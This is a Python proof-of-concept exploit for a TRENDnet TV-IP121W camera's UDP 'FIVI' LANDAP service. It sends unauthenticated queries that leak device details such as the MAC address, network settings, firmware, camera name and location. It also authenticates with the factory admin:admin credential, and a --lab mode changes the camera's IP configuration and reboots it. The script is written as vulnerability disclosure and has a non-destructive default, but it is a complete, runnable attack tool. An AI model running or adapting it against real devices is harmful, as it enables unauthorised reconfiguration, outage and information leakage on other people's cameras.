#!/usr/bin/env python3
"""TRENDnet TV-IP121W 1.1.1 Build 36 - LANDAP (FIVI) proof of concept.

The camera runs /sbin/ipfind, a UDP service on port 62720 that speaks the
"FIVI" LANDAP protocol:

  byte 0..3   "FIVI"
  byte 4..7   00 00 00 01
  byte 8      identifier 0x0A
  byte 9..10  opcode (little endian)
  byte 0x11   6-byte device MAC           (opcode 2 request)
  byte 0x1D   Base64(user)                (opcode 2 request)
  byte 0x5D   Base64(password)            (opcode 2 request)
  byte 0x9C   WAN policy (0=static, 1=dhcp)
  byte 0x9F   IP address                  (opcode 2 request)
  byte 0xA3   netmask                     (opcode 2 request)
  byte 0xA7   gateway                     (opcode 2 request)

Opcode 1 (QueryDeviceInfo) is unauthenticated and returns 541 bytes of device
state. Opcode 2 (SetIPAddress) authenticates with the web administrator
credential carried as reversible Base64, then rewrites /tmp/config/net.conf
and calls /sbin/reboot; the stored values are applied by /etc/init.d/network.sh
at the next boot.

Default behaviour (non-destructive):
  * opcode 1: print the leaked device state;
  * opcode 2: send the factory credential admin:admin together with the
    device's current network parameters. The firmware detects that nothing
    changes and returns through the "no change" branch, so the reply proves the
    credential gate is passed without modifying the device;
  * opcode 2 with a wrong password: control, authentication must be rejected.

--lab performs the destructive variant (new IP address, configuration write and
reboot). Only use it against a device you are allowed to reconfigure.

Usage: python3 poc.py <host> [port] [--lab]
"""
import base64
import socket
import struct
import sys

PKT_LEN = 0xAB
IDENT = 0x0A
DEFAULT_PORT = 62720
FACTORY_USER = "admin"
FACTORY_PASS = "admin"


def build(opcode, size=PKT_LEN):
    p = bytearray(size)
    p[0:4] = b"FIVI"
    p[4:8] = b"\x00\x00\x00\x01"
    p[8] = IDENT
    p[9:11] = struct.pack("<H", opcode)
    return p


def query(host, port):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(4)
    sock.sendto(bytes(build(1)), (host, port))
    data, _ = sock.recvfrom(2048)
    return data


def set_ip(host, port, mac, ip, netmask, gateway, user, password, policy=0):
    p = build(2)
    p[0x11:0x17] = mac
    p[0x9C] = 0
    p[0x9D:0x9F] = struct.pack(">H", policy)
    p[0x9F:0xA3] = socket.inet_aton(ip)
    p[0xA3:0xA7] = socket.inet_aton(netmask)
    p[0xA7:0xAB] = socket.inet_aton(gateway)
    u = base64.b64encode(user.encode())
    w = base64.b64encode(password.encode())
    p[0x1D:0x1D + len(u)] = u
    p[0x5D:0x5D + len(w)] = w
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(4)
    sock.sendto(bytes(p), (host, port))
    try:
        data, _ = sock.recvfrom(2048)
        return data
    except socket.timeout:
        return None


def main():
    args = [a for a in sys.argv[1:] if not a.startswith("--")]
    lab = "--lab" in sys.argv
    if not args:
        print(__doc__)
        return 1
    host = args[0]
    port = int(args[1]) if len(args) > 1 else DEFAULT_PORT

    info = query(host, port)
    mac = info[0x11:0x17]
    ip = info[0x0D:0x11]
    netmask = info[0x11B:0x11F]
    gateway = info[0x11F:0x123]
    print("[1] QueryDeviceInfo reply: %d bytes (no authentication)" % len(info))
    print("    MAC         : " + ":".join("%02x" % b for b in mac))
    print("    IP          : " + socket.inet_ntoa(ip))
    print("    netmask     : " + socket.inet_ntoa(netmask))
    print("    gateway     : " + socket.inet_ntoa(gateway))
    print("    model       : " + info[0x7D:0x8D].split(b"\x00")[0].decode("latin1"))
    print("    fw version  : " + info[0x8D:0x95].split(b"\x00")[0].decode("latin1"))
    print("    camera name : " + info[0x9B:0xDB].split(b"\x00")[0].decode("latin1"))
    print("    location    : " + info[0xDB:0x11B].split(b"\x00")[0].decode("latin1"))
    print("    http/rtsp   : %d/%d" % struct.unpack("<HH", info[0x12B:0x12F]))

    if lab:
        ip_s, mask_s, gw_s = "192.0.2.99", "255.255.255.0", "192.0.2.1"
        print("[2] LAB MODE: SetIPAddress -> %s/%s gw %s (writes config, reboots)"
              % (ip_s, mask_s, gw_s))
    else:
        ip_s, mask_s, gw_s = (socket.inet_ntoa(ip), socket.inet_ntoa(netmask),
                              socket.inet_ntoa(gateway))
        print("[2] SetIPAddress with factory credential %s:%s, current parameters "
              "(non-destructive)" % (FACTORY_USER, FACTORY_PASS))

    reply = set_ip(host, port, mac, ip_s, mask_s, gw_s, FACTORY_USER, FACTORY_PASS)
    if reply is None:
        print("    no reply (authentication silently dropped)")
        return 1
    print("    reply %d bytes, authentication result byte[0x17]=%d "
          "(0=accepted, 1=rejected)" % (len(reply), reply[0x17]))

    control = set_ip(host, port, mac, ip_s, mask_s, gw_s, FACTORY_USER, "wrongpass")
    if control is not None:
        print("    control (wrong password): authentication result byte[0x17]=%d"
              % control[0x17])
    return 0


if __name__ == "__main__":
    sys.exit(main())
